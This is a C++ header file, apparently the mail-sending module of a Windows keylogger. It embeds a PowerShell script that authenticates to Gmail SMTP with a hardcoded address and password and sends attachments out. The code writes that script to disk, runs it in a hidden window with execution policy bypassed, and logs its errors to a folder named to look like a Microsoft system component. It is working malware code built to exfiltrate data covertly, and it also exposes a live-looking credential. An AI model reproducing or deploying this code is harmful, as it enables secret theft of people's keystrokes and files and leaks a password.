#ifndef SENDMAIL_H
#define SENDMAIL_H

#include <fstream>
#include <string>
#include <vector>
#include "windows.h"
#include "IO.h"
#include "Timer.h"
#include "Helper.h"

#define SCRIPT_NAME "sm.ps1"

namespace Mail
{
#define X_EM_TO "dennisbed1234@gmail.com"
#define X_EM_FROM "dennisbed1234@gmail.com"
#define X_EM_PASS "kmbxfgncmmojdqod"

    inline const std::string PowerShellScript =
"Param(\r\n"
"    [String]$Att,\r\n"
"    [String]$Subj,\r\n"
"    [String]$Body\r\n"
")\r\n\r\n"
"Function Write-SmtpError {\r\n"
"    Param([String]$Stage, [System.Management.Automation.ErrorRecord]$ErrRec)\r\n"
"    try {\r\n"
"        $errDir = Join-Path $env:APPDATA \"Microsoft\\CLR\"\r\n"
"        if (-not (Test-Path -LiteralPath $errDir)) { New-Item -ItemType Directory -Path $errDir -Force | Out-Null }\r\n"
"        $errFile = Join-Path $errDir \"smtp_err.txt\"\r\n"
"        $msg = \"$(Get-Date -Format o) | $Stage | $($ErrRec.Exception.GetType().FullName): $($ErrRec.Exception.Message)\"\r\n"
"        Add-Content -LiteralPath $errFile -Value $msg -Encoding UTF8\r\n"
"    }\r\n"
"    catch { }\r\n"
"}\r\n\r\n"
"Function Send-EMail {\r\n"
"    Param (\r\n"
"        [Parameter(Mandatory=$true)][String]$To,\r\n"
"        [Parameter(Mandatory=$true)][String]$From,\r\n"
"        [Parameter(Mandatory=$true)][String]$Password,\r\n"
"        [Parameter(Mandatory=$true)][String]$Subject,\r\n"
"        [Parameter(Mandatory=$true)][String]$Body,\r\n"
"        [Parameter(Mandatory=$true)][String]$attachment\r\n"
"    )\r\n"
"    $validFiles = @()\r\n"
"    $tcp = $null\r\n"
"    $ssl = $null\r\n"
"    $reader = $null\r\n"
"    $writer = $null\r\n"
"    try {\r\n"
"        $Srv = \"smtp.gmail.com\"\r\n"
"        if (-not [string]::IsNullOrWhiteSpace($attachment) -and ($attachment -ne \"none\")) {\r\n"
"            try {\r\n"
"                $Attachments = $attachment -split \"::\"\r\n"
"                ForEach ($val in $Attachments) {\r\n"
"                    $trimmed = $val.Trim()\r\n"
"                    if (-not [string]::IsNullOrWhiteSpace($trimmed) -and ($trimmed -ne \"none\") -and (Test-Path -LiteralPath $trimmed -PathType Leaf)) {\r\n"
"                        $validFiles += $trimmed\r\n"
"                    }\r\n"
"                }\r\n"
"            }\r\n"
"            catch {\r\n"
"                Write-SmtpError -Stage \"Attachment\" -ErrRec $_\r\n"
"                exit 2\r\n"
"            }\r\n"
"        }\r\n"
"        $tcp = New-Object System.Net.Sockets.TcpClient($Srv, 465)\r\n"
"        $tcp.SendTimeout = 15000\r\n"
"        $tcp.ReceiveTimeout = 15000\r\n"
"        $ssl = New-Object System.Net.Security.SslStream($tcp.GetStream(), $false)\r\n"
"        $ssl.AuthenticateAsClient($Srv)\r\n"
"        $reader = New-Object System.IO.StreamReader($ssl, [System.Text.Encoding]::ASCII)\r\n"
"        $writer = New-Object System.IO.StreamWriter($ssl, [System.Text.Encoding]::ASCII)\r\n"
"        $writer.NewLine = \"`r`n\"\r\n"
"        $writer.AutoFlush = $true\r\n"
"        $null = $reader.ReadLine()\r\n"
"        $writer.WriteLine(\"EHLO localhost\")\r\n"
"        while (($line = $reader.ReadLine()) -match \"^250-\") { }\r\n"
"        $writer.WriteLine(\"AUTH LOGIN\")\r\n"
"        if ($reader.ReadLine() -notmatch \"^334\") { throw \"AUTH LOGIN rejected\" }\r\n"
"        $writer.WriteLine([Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes($From)))\r\n"
"        if ($reader.ReadLine() -notmatch \"^334\") { throw \"Username rejected\" }\r\n"
"        $writer.WriteLine([Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes($Password)))\r\n"
"        if ($reader.ReadLine() -notmatch \"^235\") { throw \"Password rejected\" }\r\n"
"        $writer.WriteLine(\"MAIL FROM:<$From>\")\r\n"
"        if ($reader.ReadLine() -notmatch \"^250\") { throw \"MAIL FROM rejected\" }\r\n"
"        $writer.WriteLine(\"RCPT TO:<$To>\")\r\n"
"        if ($reader.ReadLine() -notmatch \"^250\") { throw \"RCPT TO rejected\" }\r\n"
"        $writer.WriteLine(\"DATA\")\r\n"
"        if ($reader.ReadLine() -notmatch \"^354\") { throw \"DATA rejected\" }\r\n"
"        $escapedBody = ($Body -replace \"`r?`n\", \"`r`n\") -replace \"(?m)^\\.\", \"..\"\r\n"
"        if ($validFiles.Count -gt 0) {\r\n"
"            $boundary = \"====_Boundary_\" + [Guid]::NewGuid().ToString(\"N\") + \"====\"\r\n"
"            $sb = New-Object System.Text.StringBuilder\r\n"
"            [void]$sb.Append(\"From: $From`r`nTo: $To`r`nSubject: $Subject`r`nMIME-Version: 1.0`r`nContent-Type: multipart/mixed; boundary=`\"$boundary`\"`r`n`r`n\")\r\n"
"            [void]$sb.Append(\"--$boundary`r`nContent-Type: text/plain; charset=utf-8`r`nContent-Transfer-Encoding: 8bit`r`n`r`n$escapedBody`r`n`r`n\")\r\n"
"            foreach ($filePath in $validFiles) {\r\n"
"                $fileName = [System.IO.Path]::GetFileName($filePath)\r\n"
"                $b64 = [Convert]::ToBase64String([System.IO.File]::ReadAllBytes($filePath))\r\n"
"                $wrapped = ($b64 -replace \"(.{76})\", \"`$1`r`n\").TrimEnd(\"`r\", \"`n\")\r\n"
"                [void]$sb.Append(\"--$boundary`r`nContent-Type: application/octet-stream; name=`\"$fileName`\"`r`nContent-Transfer-Encoding: base64`r`nContent-Disposition: attachment; filename=`\"$fileName`\"`r`n`r`n$wrapped`r`n`r`n\")\r\n"
"            }\r\n"
"            [void]$sb.Append(\"--$boundary--`r`n.\")\r\n"
"            $writer.WriteLine($sb.ToString())\r\n"
"        }\r\n"
"        else {\r\n"
"            $msgText = \"From: $From`r`nTo: $To`r`nSubject: $Subject`r`nContent-Type: text/plain; charset=utf-8`r`n`r`n$escapedBody`r`n.\"\r\n"
"            $writer.WriteLine($msgText)\r\n"
"        }\r\n"
"        if ($reader.ReadLine() -notmatch \"^250\") { throw \"DATA send failed\" }\r\n"
"        $writer.WriteLine(\"QUIT\")\r\n"
"        $null = $reader.ReadLine()\r\n"
"        Remove-Variable -Name Password -ErrorAction SilentlyContinue\r\n"
"        exit 7\r\n"
"    }\r\n"
"    catch {\r\n"
"        Write-SmtpError -Stage \"Send-EMail\" -ErrRec $_\r\n"
"        exit 3\r\n"
"    }\r\n"
"    finally {\r\n"
"        if ($null -ne $writer) { $writer.Dispose() }\r\n"
"        if ($null -ne $reader) { $reader.Dispose() }\r\n"
"        if ($null -ne $ssl) { $ssl.Dispose() }\r\n"
"        if ($null -ne $tcp) { $tcp.Dispose() }\r\n"
"    }\r\n"
"} #End Function Send-EMail\r\n"
"try {\r\n"
"    Send-EMail -attachment $Att -To \"" +
std::string(X_EM_TO) +
"\" -Body $Body -Subject $Subj -Password \"" +
std::string(X_EM_PASS) +
"\" -From \"" +
std::string(X_EM_FROM) +
"\"\r\n"
"}\r\n"
"catch {\r\n"
"    Write-SmtpError -Stage \"TopLevel\" -ErrRec $_\r\n"
"    exit 4\r\n"
"}";

#undef X_EM_FROM
#undef X_EM_TO
#undef X_EM_PASS

    inline std::string StringReplace(std::string s, const std::string &what, const std::string &with)
    {
        if (what.empty())
            return s;
        size_t sp = 0;

        while ((sp = s.find(what, sp)) != std::string::npos)
        {
            s.replace(sp, what.length(), with);
            sp += with.length();
        }
        return s;
    }

    inline std::string SanitizeCmdArg(std::string s)
    {
        s = StringReplace(s, "\r", " ");
        s = StringReplace(s, "\n", " ");
        s = StringReplace(s, "\"", "'");
        return s;
    }

    inline bool CheckFileExists(const std::string &f)
    {
        std::ifstream file(f);
        return file.good();
    }

    inline bool CreateScript()
    {
        std::ofstream script(IO::GetOurPath(true) + std::string(SCRIPT_NAME));

        if (!script)
            return false;
        script << PowerShellScript;

        if (!script)
            return false;

        script.close();
        return true;
    }

    inline Timer m_timer;

    inline int SendMail(const std::string &subject, const std::string &body, const std::string &attachments)
    {
        bool ok = IO::MKDir(IO::GetOurPath(true));
        if (!ok)
            return -1;

        std::string scr_path = IO::GetOurPath(true) + std::string(SCRIPT_NAME);

        ok = CreateScript();
        if (!ok)
            return -2;

        std::string safe_subj = SanitizeCmdArg(subject);
        std::string safe_body = SanitizeCmdArg(body);
        std::string safe_att  = SanitizeCmdArg(attachments);

        std::string param = "-ExecutionPolicy ByPass -File \"" + scr_path +
                            "\" -Subj \"" + safe_subj +
                            "\" -Body \"" + safe_body +
                            "\" -Att \"" + safe_att + "\"";

        SHELLEXECUTEINFO shExecInfo{};
        shExecInfo.cbSize = sizeof(SHELLEXECUTEINFO);
        shExecInfo.fMask = SEE_MASK_NOCLOSEPROCESS;
        shExecInfo.hwnd = NULL;
        shExecInfo.lpVerb = "open";
        shExecInfo.lpFile = "powershell";
        shExecInfo.lpParameters = param.c_str();
        shExecInfo.lpDirectory = NULL;
        shExecInfo.nShow = SW_HIDE;
        shExecInfo.hInstApp = NULL;

        ok = (bool)ShellExecuteEx(&shExecInfo);
        if (!ok)
        {
            if (shExecInfo.hProcess != NULL)
                CloseHandle(shExecInfo.hProcess);
            return -3;
        }

        WaitForSingleObject(shExecInfo.hProcess, 10000);
        DWORD exit_code = 100;
        GetExitCodeProcess(shExecInfo.hProcess, &exit_code);

        HANDLE hProc = shExecInfo.hProcess;
        m_timer.SetFunction([hProc]()
        {
            if (hProc == NULL)
                return;

            DWORD async_code = STILL_ACTIVE;
            WaitForSingleObject(hProc, 60000);
            GetExitCodeProcess(hProc, &async_code);
            if (async_code == STILL_ACTIVE)
            {
                TerminateProcess(hProc, 100);
                async_code = 100;
            }
            CloseHandle(hProc);
            Helper::WriteAppLog("<From SendMail> Return code: " + Helper::ToString((int)async_code));
        });

        m_timer.RepeatCount(1L);
        m_timer.SetInterval(10L);
        m_timer.Start(true);
        return (int)exit_code;
    }

    inline int SendMail(const std::string &subject, const std::string &body, const std::vector<std::string> &att)
    {
        std::string attachments = "";
        if (att.size() == 1U)
            attachments = att.at(0);
        else if (!att.empty())
        {
            for (const auto &v : att)
                attachments += v + "::";
            attachments = attachments.substr(0, attachments.length() - 2);
        }
        return SendMail(subject, body, attachments);
    }
}
#endif // SENDMAIL_H
